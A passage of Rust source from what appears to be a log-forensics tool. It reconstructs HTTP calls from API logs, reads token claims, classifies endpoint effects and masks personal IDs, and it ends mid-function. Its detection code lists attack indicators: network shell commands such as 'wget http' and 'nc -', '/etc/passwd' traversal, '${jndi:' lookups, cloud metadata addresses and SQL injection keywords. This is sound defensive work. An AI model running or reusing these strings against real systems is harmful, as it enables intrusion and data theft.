//! Turns log events into HTTP calls and pulls out the evidence each call carries:
//! query fields, record IDs, token claims, and what the endpoint does.

use crate::model::{path_template, LogEntry};
use crate::watch::{parse_query_params, percent_decode};
use base64::Engine;
use serde_json::Value;
use std::collections::hash_map::DefaultHasher;
use std::collections::HashMap;
use std::hash::{Hash, Hasher};

/// How the client address of a call is known.
#[derive(Debug, Clone, PartialEq)]
pub enum IpLink {
    Unknown,
    /// Written in the log event.
    Recorded(String),
    /// One Cloudflare call matches on time, method, path and query string.
    Exact(String),
    /// Only one address made this call at that time, but the query could not be compared.
    Likely(String),
    /// Several addresses made the same call at the same time.
    Ambiguous(Vec<String>),
}

impl IpLink {
    pub fn ip(&self) -> Option<&str> {
        match self {
            Self::Recorded(ip) | Self::Exact(ip) | Self::Likely(ip) => Some(ip),
            Self::Unknown | Self::Ambiguous(_) => None,
        }
    }

    pub fn is_proven(&self) -> bool {
        matches!(self, Self::Recorded(_) | Self::Exact(_))
    }

    pub fn label(&self) -> &'static str {
        match self {
            Self::Unknown => "unknown",
            Self::Recorded(_) => "recorded",
            Self::Exact(_) => "exact match",
            Self::Likely(_) => "likely match",
            Self::Ambiguous(_) => "ambiguous",
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, PartialOrd, Ord)]
pub enum RecordKind {
    Client,
    Account,
    User,
    DynamicsUser,
    Email,
    IdNumber,
    Document,
}

impl RecordKind {
    pub fn label(self) -> &'static str {
        match self {
            Self::Client => "Client",
            Self::Account => "Account",
            Self::User => "User",
            Self::DynamicsUser => "Dynamics user",
            Self::Email => "Email or username",
            Self::IdNumber => "ID number",
            Self::Document => "Document",
        }
    }

    fn from_param(name: &str) -> Option<Self> {
        Some(match name.to_ascii_lowercase().as_str() {
            "crmnumber" | "crmno" | "crm" | "clientid" | "clientnumber" => Self::Client,
            "account" | "accountnumber" | "accountno" | "externalaccount" => Self::Account,
            "userid" | "aspnetuserid" | "aspuserid" | "systemuserid" => Self::User,
            "dynamicsuserid" | "dynamicuserid" | "contactid" => Self::DynamicsUser,
            "email" | "emailaddress" | "username" => Self::Email,
            "identitynumber" | "idnumber" | "passportnumber" => Self::IdNumber,
            "docid" | "documentid" => Self::Document,
            _ => return None,
        })
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Hash, PartialOrd, Ord)]
pub struct Record {
    pub kind: RecordKind,
    pub value: String,
}

/// Claims read from a token in a URL. The signature is not checked, so these are claims only.
#[derive(Debug, Clone, PartialEq)]
pub struct Token {
    /// Hash of the token, so two uses can be compared without keeping the token.
    pub key: u64,
    pub user: Option<String>,
    pub roles: Vec<String>,
    /// Signed with `alg: none`, which means not signed at all.
    pub unsigned: bool,
}

/// What a successful call to an endpoint does.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum Effect {
    Login,
    ChangeRole,
    ChangeEmail,
    ChangePassword,
    ChangeAccount,
    ChangeOther,
    ReadData,
    Other,
}

impl Effect {
    pub fn is_change(self) -> bool {
        self.is_sensitive_change() || self == Self::ChangeOther
    }

    pub fn is_sensitive_change(self) -> bool {
        matches!(
            self,
            Self::ChangeRole | Self::ChangeEmail | Self::ChangePassword | Self::ChangeAccount
        )
    }
}

#[derive(Debug, Clone, PartialEq)]
pub struct Call {
    /// Index into the loaded log entries.
    pub entry: usize,
    /// When the call was logged, epoch milliseconds.
    pub time_ms: i64,
    /// Log time minus the elapsed time.
    pub start_ms: i64,
    pub method: String,
    /// Path without the query string.
    pub path: String,
    /// Path with IDs collapsed, for display.
    pub route: String,
    /// Lowercase route. The same endpoint is logged with different casing.
    pub route_key: String,
    pub status: i64,
    pub params: Vec<(String, String)>,
    pub records: Vec<Record>,
    pub token: Option<Token>,
    pub user: Option<String>,
    pub ip: IpLink,
    pub server: String,
    pub correlation: Option<String>,
    pub effect: Effect,
    /// Set when the request itself looks like an attack.
    pub attack: Option<&'static str>,
    /// Name of the body field that holds the attack, when it was not in the URL. Empty when
    /// the body could not be read as fields.
    pub attack_field: Option<String>,
    /// Fields of the request body, as `path.to.field` and value. Passwords, tokens and OTPs
    /// are left out. Kept apart from `params`, which are compared with Cloudflare.
    pub body_fields: Vec<(String, String)>,
    /// Attack tool named by the user agent.
    pub scanner: Option<&'static str>,
    /// A call the API made to another service. What it sent is not something a client sent.
    pub outgoing: bool,
    /// Types of the Blackbox security events of this request, without the ordinary ones.
    pub security: Vec<String>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum OtpStep {
    Send,
    Check,
}

/// Text that closes a value early to change a SQL or OData query.
pub const INJECTION: &str = "Query injection";
pub const COMMAND: &str = "Command injection";
/// A URL that makes the server call something only the server can reach.
pub const INTERNAL_URL: &str = "Request to an internal address";
const LOOKUP: &str = "Log4Shell lookup";

impl Call {
    pub fn ok(&self) -> bool {
        (200..300).contains(&self.status)
    }

    pub fn rejected(&self) -> bool {
        matches!(self.status, 401 | 403 | 405 | 415 | 429)
    }

    pub fn denied(&self) -> bool {
        matches!(self.status, 401 | 403)
    }

    /// Endpoints that send a one-time PIN, or check one.
    pub fn otp_step(&self) -> Option<OtpStep> {
        let name = self.route_key.rsplit('/').next().unwrap_or("");
        let has = |words: &[&str]| words.iter().any(|w| name.contains(w));
        if self.outgoing || !name.contains("otp") {
            None
        } else if has(&["verify", "validate", "confirm", "check"]) {
            Some(OtpStep::Check)
        } else if has(&["send", "request", "generate"]) {
            Some(OtpStep::Send)
        } else {
            None
        }
    }

    /// The account a login or OTP call is about. A client ID can name an app, so it is not used.
    pub fn account(&self) -> Option<(RecordKind, &str)> {
        if let Some(user) = self.token.as_ref().and_then(|t| t.user.as_deref()) {
            return Some((RecordKind::User, user));
        }
        [RecordKind::Email, RecordKind::User, RecordKind::IdNumber]
            .into_iter()
            .find_map(|kind| self.records.iter().find(|r| r.kind == kind))
            .map(|r| (r.kind, r.value.as_str()))
            .or_else(|| {
                let user = self.user.as_deref()?;
                (!matches!(user, "anonymous" | "unknown" | "null" | "n/a" | "-"))
                    .then_some((RecordKind::User, user))
            })
    }

    /// Add what the second copy of the same request knows and this one does not.
    fn absorb(&mut self, other: Call) {
        if self.ip == IpLink::Unknown {
            self.ip = other.ip;
        }
        self.user = self.user.take().or(other.user);
        self.token = self.token.take().or(other.token);
        self.scanner = self.scanner.or(other.scanner);
        if self.attack.is_none() {
            self.attack = other.attack;
            self.attack_field = other.attack_field;
        }
        if self.body_fields.is_empty() {
            self.body_fields = other.body_fields;
        }
        self.records.extend(other.records);
        self.records.sort();
        self.records.dedup();
    }
}

/// One call per HTTP request, in time order.
pub fn collect_calls(entries: &[LogEntry]) -> Vec<Call> {
    let mut calls: Vec<Call> = Vec::new();
    // A request can be written by both the file log and Blackbox.
    let mut seen: HashMap<(String, String, i64), usize> = HashMap::new();
    // The API writes the logged-in user only into the text of its error events.
    let users: HashMap<&str, String> = entries
        .iter()
        .filter_map(|e| {
            let user = crate::clusters::report_field(&e.message, "User")?;
            Some((e.correlation_id()?, user.to_ascii_lowercase()))
        })
        .collect();
    let mut security = Vec::new();
    for (i, entry) in entries.iter().enumerate() {
        if entry.collection_name() == Some("security_events") {
            security.push(i);
            continue;
        }
        let Some(mut call) = call_from_entry(i, entry) else {
            continue;
        };
        if call.user.is_none() {
            call.user = call
                .correlation
                .as_deref()
                .and_then(|c| users.get(c).cloned());
        }
        if let Some(corr) = call.correlation.clone() {
            let key = (
                corr,
                format!("{} {}", call.method, call.route_key),
                call.status,
            );
            if let Some(&at) = seen.get(&key) {
                calls[at].absorb(call);
                continue;
            }
            seen.insert(key, calls.len());
        }
        calls.push(call);
    }
    add_security_events(entries, &security, &mut calls);
    calls.sort_by_key(|c| c.time_ms);
    calls
}

/// Blackbox writes sign-in and access results as separate events. They go to the request with
/// the same trace. An event without a request becomes a call with status 0.
fn add_security_events(entries: &[LogEntry], events: &[usize], calls: &mut Vec<Call>) {
    if events.is_empty() {
        return;
    }
    let mut by_trace: HashMap<String, Vec<usize>> = HashMap::new();
    for (n, call) in calls.iter().enumerate().filter(|(_, c)| !c.outgoing) {
        if let Some(trace) = &call.correlation {
            by_trace.entry(trace.clone()).or_default().push(n);
        }
    }
    for &i in events {
        let entry = &entries[i];
        let Some(time) = entry.timestamp else {
            continue;
        };
        let kind = security_type(entry);
        let ordinary = SecurityKind::of(&kind) == SecurityKind::Ordinary;
        let mut event = build_call(
            i,
            time.timestamp_millis(),
            entry.request_method().unwrap_or(""),
            entry.request_path_base().unwrap_or("(no endpoint)"),
            &entry.query_string().unwrap_or_default(),
            0,
        );
        fill_from_entry(&mut event, entry);
        let trace = event.correlation.clone();
        let same = trace
            .as_ref()
            .and_then(|t| by_trace.get(t))
            .and_then(|list| {
                list.iter()
                    .find(|&&n| calls[n].route_key == event.route_key)
                    .or(list.first())
                    .copied()
            });
        match same {
            Some(n) => {
                calls[n].absorb(event);
                if !ordinary {
                    calls[n].security.push(kind);
                }
            }
            None if ordinary => {}
            None => {
                event.security.push(kind);
                if let Some(trace) = trace {
                    by_trace.entry(trace).or_default().push(calls.len());
                }
                calls.push(event);
            }
        }
    }
}

/// `authentication.failed`. Only plain names are kept, so no client text ends up in a finding.
fn security_type(entry: &LogEntry) -> String {
    let name = ["Operation", "EventType"]
        .iter()
        .find_map(|k| entry.properties.get(*k).and_then(Value::as_str))
        .unwrap_or("")
        .trim()
        .to_ascii_lowercase();
    let plain = (1..=60).contains(&name.len())
        && name
            .chars()
            .all(|c| c.is_ascii_alphabetic() || matches!(c, '.' | '_' | '-'));
    if plain {
        name
    } else {
        "unnamed".into()
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum SecurityKind {
    /// A sign-in or permission check that worked.
    Ordinary,
    /// A token or login that was refused.
    Failed,
    /// Signed in, but not allowed.
    Denied,
    /// Asked to sign in first. Expired sessions do this all day.
    Challenge,
    Unknown,
}

impl SecurityKind {
    pub fn of(name: &str) -> Self {
        let last = name.rsplit('.').next().unwrap_or(name);
        match last {
            "success" | "succeeded" | "permit" | "permitted" | "granted" => Self::Ordinary,
            "failed" | "failure" => Self::Failed,
            "forbid" | "forbidden" | "denied" | "deny" => Self::Denied,
            "challenge" => Self::Challenge,
            _ => Self::Unknown,
        }
    }
}

fn call_from_entry(index: usize, entry: &LogEntry) -> Option<Call> {
    let time_ms = entry.timestamp?.timestamp_millis();
    let method = entry.request_method()?;
    let status = entry.effective_status()?;
    let path = entry.request_path_base()?;
    let query = entry.query_string().unwrap_or_default();
    let mut call = build_call(index, time_ms, method, path, &query, status);
    call.start_ms = time_ms - entry.elapsed_ms().unwrap_or(0.0).max(0.0) as i64;
    call.outgoing = entry
        .properties
        .get("EventCategory")
        .and_then(Value::as_str)
        == Some("outbound_http");
    fill_from_entry(&mut call, entry);
    if !call.outgoing {
        if let Some(body) = entry.properties.get("RequestBody") {
            read_body(&mut call, body);
        }
    }
    Some(call)
}

fn fill_from_entry(call: &mut Call, entry: &LogEntry) {
    call.user = entry.user_id().map(str::to_ascii_lowercase);
    if let Some(ip) = entry.source_ip() {
        call.ip = IpLink::Recorded(ip.to_string());
    }
    call.server = ["MachineName", "Server"]
        .iter()
        .find_map(|k| entry.properties.get(*k).and_then(Value::as_str))
        .unwrap_or("")
        .to_string();
    call.correlation = entry.correlation_id().map(str::to_string);
    if !call.outgoing {
        call.scanner = user_agent(entry).and_then(|a| scanner_name(&a));
    }
}

fn user_agent(entry: &LogEntry) -> Option<String> {
    let direct = ["UserAgent", "User-Agent", "ClientRequestUserAgent"]
        .iter()
        .find_map(|k| entry.properties.get(*k).and_then(Value::as_str));
    let header = || {
        let headers = entry.properties.get("RequestHeaders")?.as_object()?;
        let (_, value) = headers
            .iter()
            .find(|(k, _)| k.eq_ignore_ascii_case("user-agent"))?;
        value.as_str().or_else(|| value.get(0)?.as_str())
    };
    direct.or_else(header).map(str::to_ascii_lowercase)
}

fn scanner_name(agent: &str) -> Option<&'static str> {
    const SCANNERS: &[&str] = &[
        "sqlmap",
        "nikto",
        "nuclei",
        "nmap",
        "masscan",
        "zgrab",
        "gobuster",
        "dirbuster",
        "dirsearch",
        "feroxbuster",
        "ffuf",
        "wfuzz",
        "wpscan",
        "acunetix",
        "netsparker",
        "nessus",
        "openvas",
        "zaproxy",
        "burpsuite",
        "arachni",
        "havij",
        "jaeles",
    ];
    SCANNERS.iter().find(|s| agent.contains(**s)).copied()
}

pub fn build_call(
    entry: usize,
    time_ms: i64,
    method: &str,
    path: &str,
    query: &str,
    status: i64,
) -> Call {
    let method = method.to_ascii_uppercase();
    let params = parse_query_params(query);
    let route = path_template(path);
    let attack = attack_reason(path, &params);
    let token = params.iter().find_map(|(_, v)| read_token(v));
    let mut records: Vec<Record> = params
        .iter()
        .filter_map(|(name, value)| {
            let kind = RecordKind::from_param(name)?;
            Some(Record {
                kind,
                value: record_value(value)?,
            })
        })
        .collect();
    records.sort();
    records.dedup();
    Call {
        entry,
        time_ms,
        start_ms: time_ms,
        path: path.to_string(),
        route_key: route.to_ascii_lowercase(),
        effect: classify_route(&route, &method),
        method,
        route,
        status,
        params,
        records,
        token,
        user: None,
        ip: IpLink::Unknown,
        server: String::new(),
        correlation: None,
        attack,
        attack_field: None,
        body_fields: Vec::new(),
        scanner: None,
        outgoing: false,
        security: Vec::new(),
    }
}

// ---- Request body ----

const BODY_BYTES: usize = 256 * 1024;
const BODY_DEPTH: usize = 6;
const BODY_FIELDS: usize = 300;
const VALUE_BYTES: usize = 4096;
const BODY_RECORDS: usize = 50;

fn read_body(call: &mut Call, body: &Value) {
    let mut fields = Vec::new();
    let mut unread = None;
    match body {
        Value::String(text) => {
            let text = text.trim();
            if text.len() > BODY_BYTES {
                return;
            }
            if text.starts_with(['{', '[']) {
                match serde_json::from_str(text) {
                    Ok(value) => walk_body("", &value, 0, &mut fields),
                    Err(_) => unread = Some(text),
                }
            } else if text.contains('=') && !text.contains(['\n', '<']) {
                for (name, value) in parse_query_params(text) {
                    add_field(&field_path("", &name), &name, &value, &mut fields);
                }
            } else {
                unread = Some(text);
            }
        }
        other => walk_body("", other, 0, &mut fields),
    }
    if call.attack.is_none() {
        let found = fields
            .iter()
            .filter_map(|(name, value)| Some((body_attack(name, value)?, name.clone())))
            // Injection says the most, so it wins from other signs in the same body.
            .min_by_key(|(reason, _)| *reason != INJECTION)
            .or_else(|| Some((body_attack("", unread?)?, String::new())));
        if let Some((reason, name)) = found {
            call.attack = Some(reason);
            call.attack_field = Some(name);
        }
    }
    let records = fields.iter().filter_map(|(path, value)| {
        let kind = RecordKind::from_param(path.rsplit('.').next().unwrap_or(path))?;
        Some(Record {
            kind,
            value: record_value(value)?,
        })
    });
    call.records.extend(records.take(BODY_RECORDS));
    call.records.sort();
    call.records.dedup();
    call.body_fields = fields;
}

fn walk_body(path: &str, value: &Value, depth: usize, out: &mut Vec<(String, String)>) {
    if depth > BODY_DEPTH || out.len() >= BODY_FIELDS {
        return;
    }
    match value {
        Value::Object(map) => {
            for (name, value) in map.iter().filter(|(name, _)| !is_secret(name)) {
                walk_body(&field_path(path, name), value, depth + 1, out);
            }
        }
        Value::Array(list) => list.iter().for_each(|v| walk_body(path, v, depth + 1, out)),
        Value::String(text) => {
            // JSON inside a string is read too. Its quotes would look like injection.
            if text.trim_start().starts_with(['{', '[']) {
                if let Ok(inner) = serde_json::from_str::<Value>(text) {
                    return walk_body(path, &inner, depth + 1, out);
                }
            }
            add_field(path, "", text, out);
        }
        Value::Number(n) => add_field(path, "", &n.to_string(), out),
        Value::Bool(_) | Value::Null => {}
    }
}

fn add_field(path: &str, name: &str, value: &str, out: &mut Vec<(String, String)>) {
    if out.len() < BODY_FIELDS && !value.trim().is_empty() && !is_secret(name) {
        let end = (0..=value.len().min(VALUE_BYTES))
            .rev()
            .find(|&i| value.is_char_boundary(i))
            .unwrap_or(0);
        out.push((path.to_string(), value[..end].to_string()));
    }
}

/// The client chooses the names, so anything that does not look like a field name is hidden.
fn field_path(parent: &str, name: &str) -> String {
    let plain = (1..=40).contains(&name.len())
        && name
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-'))
        && name.chars().filter(char::is_ascii_digit).count() < 6;
    let name = if plain { name } else { "(other)" };
    if parent.is_empty() {
        name.to_string()
    } else {
        format!("{parent}.{name}")
    }
}

fn is_secret(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    [
        "password",
        "passwd",
        "passcode",
        "secret",
        "token",
        "captcha",
        "signature",
        "credential",
    ]
    .iter()
    .any(|w| lower.contains(w))
        || camel_words(name)
            .iter()
            .any(|w| matches!(w.as_str(), "pwd" | "otp" | "pin" | "cvv" | "jwt" | "code"))
}

/// A usable ID, or `None` for empty placeholders and attack text.
fn record_value(raw: &str) -> Option<String> {
    let value = raw.trim();
    let placeholder = matches!(
        value.to_ascii_lowercase().as_str(),
        "" | "0" | "null" | "undefined" | "string" | "00000000-0000-0000-0000-000000000000"
    );
    if placeholder || value.len() > 100 || injection_reason(value).is_some() {
        return None;
    }
    if value.contains(['<', '>', '\'', '"', '*', '%']) {
        return None;
    }
    Some(value.to_ascii_lowercase())
}

// ---- Tokens ----

fn read_token(value: &str) -> Option<Token> {
    let value = value.trim();
    let mut parts = value.split('.');
    let (header, payload) = (parts.next()?, parts.next()?);
    if !header.starts_with("eyJ") {
        return None;
    }
    let claims = decode_json(payload)?;
    let unsigned = decode_json(header)
        .and_then(|h| {
            h.get("alg")
                .and_then(Value::as_str)
                .map(|a| a.eq_ignore_ascii_case("none"))
        })
        .unwrap_or(false);
    let mut user = None;
    let mut roles = Vec::new();
    for (name, value) in claims.as_object()? {
        // Long claim names are URIs such as `http://schemas…/claims/role`.
        match name
            .rsplit('/')
            .next()
            .unwrap_or(name)
            .to_ascii_lowercase()
            .as_str()
        {
            "nameidentifier" | "nameid" | "sub" | "userid" | "uid" => {
                user = user.or_else(|| value.as_str().map(|s| s.to_ascii_lowercase()));
            }
            "role" | "roles" => match value {
                Value::String(s) => roles.push(s.clone()),
                Value::Array(list) => {
                    roles.extend(list.iter().filter_map(Value::as_str).map(str::to_string));
                }
                _ => {}
            },
            _ => {}
        }
    }
    roles.sort();
    roles.dedup();
    let mut hasher = DefaultHasher::new();
    value.hash(&mut hasher);
    Some(Token {
        key: hasher.finish(),
        user,
        roles,
        unsigned,
    })
}

fn decode_json(part: &str) -> Option<Value> {
    let bytes = base64::engine::general_purpose::URL_SAFE_NO_PAD
        .decode(part.trim_end_matches('='))
        .ok()?;
    serde_json::from_slice(&bytes).ok()
}

// ---- What the endpoint does ----

const CHANGE_VERBS: &[&str] = &[
    "add",
    "update",
    "edit",
    "delete",
    "remove",
    "insert",
    "reset",
    "activate",
    "deactivate",
    "link",
    "delink",
    "unlink",
    "create",
    "set",
    "change",
    "upload",
    "save",
    "assign",
    "revoke",
    "approve",
    "register",
    "import",
    "enable",
    "disable",
    "forgot",
    "resend",
];
/// Verbs that are also matched as a prefix, for names like `Edituser`.
const VERB_PREFIXES: &[&str] = &[
    "edit", "delete", "update", "insert", "remove", "reset", "delink",
];
const DATA_WORDS: &[&str] = &[
    "client",
    "clients",
    "account",
    "accounts",
    "crm",
    "crms",
    "portfolio",
    "portfolios",
    "dashboard",
    "document",
    "documents",
    "bank",
    "banking",
    "user",
    "users",
    "identity",
    "idor",
    "passport",
    "statement",
    "statements",
    "transaction",
    "transactions",
    "holdings",
    "contact",
    "contacts",
    "individual",
    "profile",
    "subscription",
    "balance",
    "email",
    "username",
];
/// Endpoints that touch the words above but hold no personal data.
const NOT_DATA_WORDS: &[&str] = &[
    "faq",
    "lookup",
    "notification",
    "notifications",
    "tab",
    "category",
];

fn classify_route(route: &str, method: &str) -> Effect {
    let segments: Vec<&str> = route
        .split('/')
        .filter(|s| !s.is_empty() && *s != "{id}")
        .collect();
    let Some(last) = segments.last() else {
        return Effect::Other;
    };
    let mut words = camel_words(last);
    // `Edituser` has no capital to split on.
    if let Some(rest) = words
        .first()
        .and_then(|w| VERB_PREFIXES.iter().find_map(|v| w.strip_prefix(v)))
        .filter(|rest| rest.len() > 2)
    {
        words.insert(1, rest.to_string());
    }
    let has = |w: &str| words.iter().any(|x| x.starts_with(w));
    let first = words.first().map(String::as_str).unwrap_or("");
    // `LoginAnalysis` starts with login but only reports on sign-ins.
    if has("authenticate")
        || (matches!(first, "login" | "signin") && !has("analysis"))
        || last.eq_ignore_ascii_case("token")
    {
        return Effect::Login;
    }
    let verb = CHANGE_VERBS.contains(&first)
        || VERB_PREFIXES.iter().any(|v| first.starts_with(v))
        || matches!(method, "DELETE" | "PUT" | "PATCH");
    if verb {
        // Writing an activity log entry is not a change anyone needs to undo.
        if has("activity") || has("log") {
            return Effect::Other;
        }
        if has("role") || has("permission") {
            return Effect::ChangeRole;
        }
        if has("password") || has("otp") || has("pin") {
            return Effect::ChangePassword;
        }
        if has("email") || has("mobile") || has("phone") {
            return Effect::ChangeEmail;
        }
        // Asking for a forgotten username changes nothing, but it can reveal one.
        if first == "forgot" {
            return Effect::ReadData;
        }
        if has("user") || has("profile") || has("client") || has("account") {
            return Effect::ChangeAccount;
        }
        return Effect::ChangeOther;
    }
    let controller = segments
        .iter()
        .rev()
        .nth(1)
        .map(|s| camel_words(s))
        .unwrap_or_default();
    let data = words
        .iter()
        .chain(&controller)
        .any(|w| DATA_WORDS.contains(&w.as_str()));
    if data && !words.iter().any(|w| NOT_DATA_WORDS.contains(&w.as_str())) {
        Effect::ReadData
    } else {
        Effect::Other
    }
}

/// `GetUserByID` → `get`, `user`, `by`, `id`.
fn camel_words(name: &str) -> Vec<String> {
    let chars: Vec<char> = name.chars().collect();
    let mut words = Vec::new();
    let mut word = String::new();
    for (i, &ch) in chars.iter().enumerate() {
        if !ch.is_ascii_alphanumeric() {
            if !word.is_empty() {
                words.push(std::mem::take(&mut word));
            }
            continue;
        }
        let after_lower = i > 0 && chars[i - 1].is_ascii_lowercase();
        let before_lower = i > 0
            && chars[i - 1].is_ascii_uppercase()
            && chars.get(i + 1).is_some_and(|n| n.is_ascii_lowercase());
        if ch.is_ascii_uppercase() && (after_lower || before_lower) && !word.is_empty() {
            words.push(std::mem::take(&mut word));
        }
        word.push(ch.to_ascii_lowercase());
    }
    if !word.is_empty() {
        words.push(word);
    }
    words
}

// ---- Attack text ----

fn attack_reason(path: &str, params: &[(String, String)]) -> Option<&'static str> {
    // Attackers often encode twice to get past filters.
    let path = percent_decode(&percent_decode(path)).to_ascii_lowercase();
    let texts: Vec<String> = params
        .iter()
        .flat_map(|(k, v)| [percent_decode(k), percent_decode(v)])
        .collect();
    if injection_reason(&path).is_some() || texts.iter().any(|t| injection_reason(t).is_some()) {
        return Some(INJECTION);
    }
    let lower: Vec<String> = texts.iter().map(|t| t.to_ascii_lowercase()).collect();
    if let Some((reason, _)) = TEXT_SIGNS
        .iter()
        .find(|(_, sign)| sign(&path) || lower.iter().any(|t| sign(t)))
    {
        return Some(reason);
    }
    if params
        .iter()
        .any(|(name, value)| is_internal_url(name, &percent_decode(value)))
    {
        return Some(INTERNAL_URL);
    }
    const SCANNED: &[&str] = &[
        ".env",
        ".git",
        ".aws",
        ".svn",
        "wp-",
        "phpmyadmin",
        "actuator",
        "web.config",
        "xmlrpc.php",
        "cgi-bin",
    ];
    if path
        .split('/')
        .any(|seg| SCANNED.iter().any(|s| seg.starts_with(s)))
    {
        return Some("Scanner path");
    }
    None
}

/// Signs that mean the same in a path, a parameter and a body. The text is lowercase.
const TEXT_SIGNS: &[(&str, fn(&str) -> bool)] = &[
    ("Path traversal", |t| {
        ["../", "..\\", "/etc/passwd", "win.ini"]
            .iter()
            .any(|p| t.contains(p))
    }),
    ("Script injection", |t| {
        ["<script", "javascript:", "onerror="]
            .iter()
            .any(|p| t.contains(p))
    }),
    (LOOKUP, |t| {
        ["${jndi:", "${${", "${lower:", "${upper:", "${env:"]
            .iter()
            .any(|p| t.contains(p))
    }),
    (COMMAND, is_command),
];

fn body_attack(path: &str, value: &str) -> Option<&'static str> {
    if injection_in_body(value) {
        return Some(INJECTION);
    }
    let lower = value.to_ascii_lowercase();
    if let Some((reason, _)) = TEXT_SIGNS.iter().find(|(_, sign)| sign(&lower)) {
        return Some(reason);
    }
    is_internal_url(path.rsplit('.').next().unwrap_or(path), value).then_some(INTERNAL_URL)
}

/// A shell separator directly followed by a command as an attacker would write it. A word such
/// as `curl` on its own is ordinary text.
fn is_command(text: &str) -> bool {
    const COMMANDS: &[&str] = &[
        "whoami",
        "cat /",
        "ls -",
        "ls /",
        "id;",
        "uname -",
        "wget http",
        "wget -",
        "curl http",
        "curl -",
        "nslookup ",
        "ping -",
        "nc -",
        "bash -",
        "sh -",
        "/bin/",
        "powershell -",
        "powershell.exe",
        "cmd.exe",
        "cmd /c",
        "certutil -",
        "ipconfig",
        "ifconfig",
        "net user",
    ];
    let runs = |rest: &str| {
        let rest = rest.trim_start();
        COMMANDS.iter().any(|c| {
            rest.strip_prefix(c).is_some_and(|after| {
                !c.ends_with(|l: char| l.is_ascii_alphanumeric())
                    || !after.starts_with(|n: char| n.is_ascii_alphanumeric())
                    || c.ends_with("http")
            })
        }) || rest
            .strip_prefix("sleep ")
            .is_some_and(|n| n.starts_with(|d: char| d.is_ascii_digit()))
    };
    [";", "|", "&", "`", "$(", "\n"].iter().any(|sep| {
        text.match_indices(sep)
            .any(|(i, _)| runs(&text[i + sep.len()..]))
    })
}

/// A URL the server itself would open: cloud metadata, a local file, or a private host.
fn is_internal_url(name: &str, value: &str) -> bool {
    let value = value.trim().to_ascii_lowercase();
    if [
        "169.254.169.254",
        "metadata.google.internal",
        "100.100.100.200",
    ]
    .iter()
    .any(|h| value.contains(h))
        || ["file://", "gopher://", "dict://"]
            .iter()
            .any(|p| value.starts_with(p))
    {
        return true;
    }
    // The browser follows these, not the server. Test sites use localhost here.
    let name = name.to_ascii_lowercase();
    if [
        "return", "redirect", "callback", "refer", "origin", "logout",
    ]
    .iter()
    .any(|w| name.contains(w))
    {
        return false;
    }
    let Some(rest) = value
        .strip_prefix("http://")
        .or_else(|| value.strip_prefix("https://"))
    else {
        return false;
    };
    let host = rest.split(['/', '?', '#']).next().unwrap_or("");
    let host = host.rsplit('@').next().unwrap_or(host);
    if host.starts_with("[::1]") {
        return true;
    }
    let host = host.split(':').next().unwrap_or(host);
    match host.parse::<std::net::Ipv4Addr>() {
        Ok(ip) => ip.is_loopback() || ip.is_private() || ip.is_link_local() || ip.is_unspecified(),
        // `http://2130706433` is another way to write 127.0.0.1.
        Err(_) => {
            host == "localhost"
                || host.ends_with(".internal")
                || (host.len() >= 8 && host.chars().all(|c| c.is_ascii_digit()))
        }
    }
}

/// Bodies hold sentences and formatted text, where a quote before `and` or `;` is normal. So
/// this asks for more than [`injection_reason`] does.
fn injection_in_body(value: &str) -> bool {
    let text = query_text(value);
    if SQL_WORDS.iter().any(|p| text.contains(p)) {
        return true;
    }
    if text.len() > 200 || text.contains(['<', '{']) {
        return false;
    }
    const VERBS: &[&str] = &[
        "drop ", "select ", "insert ", "update ", "delete ", "exec ", "declare ", "waitfor ", "--",
    ];
    text.match_indices(['\'', '"']).any(|(i, _)| {
        let rest = text[i + 1..].trim_start_matches([' ', ')', '%']);
        if let Some(after) = rest.strip_prefix("--") {
            return after.trim_matches([' ', '-']).len() <= 1;
        }
        if let Some(after) = rest.strip_prefix(';') {
            return VERBS.iter().any(|v| after.trim_start().starts_with(v));
        }
        let condition = rest
            .strip_prefix("or ")
            .or_else(|| rest.strip_prefix("and "));
        condition.is_some_and(|c| {
            c.contains('=') || c.contains("select ") || c.contains(" like '") || is_odata(c)
        })
    })
}

fn query_text(text: &str) -> String {
    let lower = text
        .to_ascii_lowercase()
        .replace("/**/", " ")
        .replace('+', " ");
    lower.split_whitespace().collect::<Vec<_>>().join(" ")
}

/// OData filters, which Dynamics uses, compare with words instead of symbols.
fn is_odata(text: &str) -> bool {
    [
        " eq ",
        " ne ",
        " gt ",
        " lt ",
        " ge ",
        " le ",
        "contains(",
        "startswith(",
        "endswith(",
    ]
    .iter()
    .any(|p| text.contains(p))
}

/// True when the injected text uses OData syntax rather than SQL.
pub fn uses_odata(call: &Call) -> bool {
    call.params.iter().chain(&call.body_fields).any(|(_, v)| {
        let text = query_text(&percent_decode(v));
        injection_reason(&text).is_some() && is_odata(&text)
    })
}

const SQL_WORDS: &[&str] = &[
    "union select",
    "union all select",
    "waitfor delay",
    "information_schema",
    "xp_cmdshell",
    "sysobjects",
    "pg_sleep(",
    "benchmark(",
    "or 1=1",
    "or '1'='1",
];

/// Conservative check. Names such as `O'Reilly` must not match.
pub fn injection_reason(text: &str) -> Option<&'static str> {
    let text = query_text(text);
    if SQL_WORDS.iter().any(|p| text.contains(p)) {
        return Some("SQL keywords");
    }
    for (i, _) in text.match_indices(['\'', '"']) {
        let rest = text[i + 1..].trim_start_matches([' ', ')', '%']);
        if rest.starts_with("--") || rest.starts_with(';') || rest.starts_with("union ") {
            return Some("SQL after a quote");
        }
        let condition = rest
            .strip_prefix("or ")
            .or_else(|| rest.strip_prefix("and "));
        if condition.is_some_and(|c| {
            c.contains(['=', '<', '>', '('])
                || c.contains(" like ")
                || c.contains("select")
                || is_odata(c)
        }) {
            return Some("condition after a quote");
        }
    }
    None
}

// ---- Masking ----

/// Short masked form that still lets two rows be told apart.
pub fn mask_record(record: &Record) -> String {
    let value = &record.value;
    match record.kind {
        RecordKind::IdNumber => "[id number]".into(),
        _ => match value.split_once('@') {
            Some((name, domain)) => {
                format!("{}***@{domain}", name.chars().take(1).collect::<String>())
            }
            None => mask_tail(value),
        },
    }
}

pub fn mask_tail(value: &str) -> String {
    let count = value.chars().count();
    let keep = (count / 3).min(4);
    format!(
        "***{}",
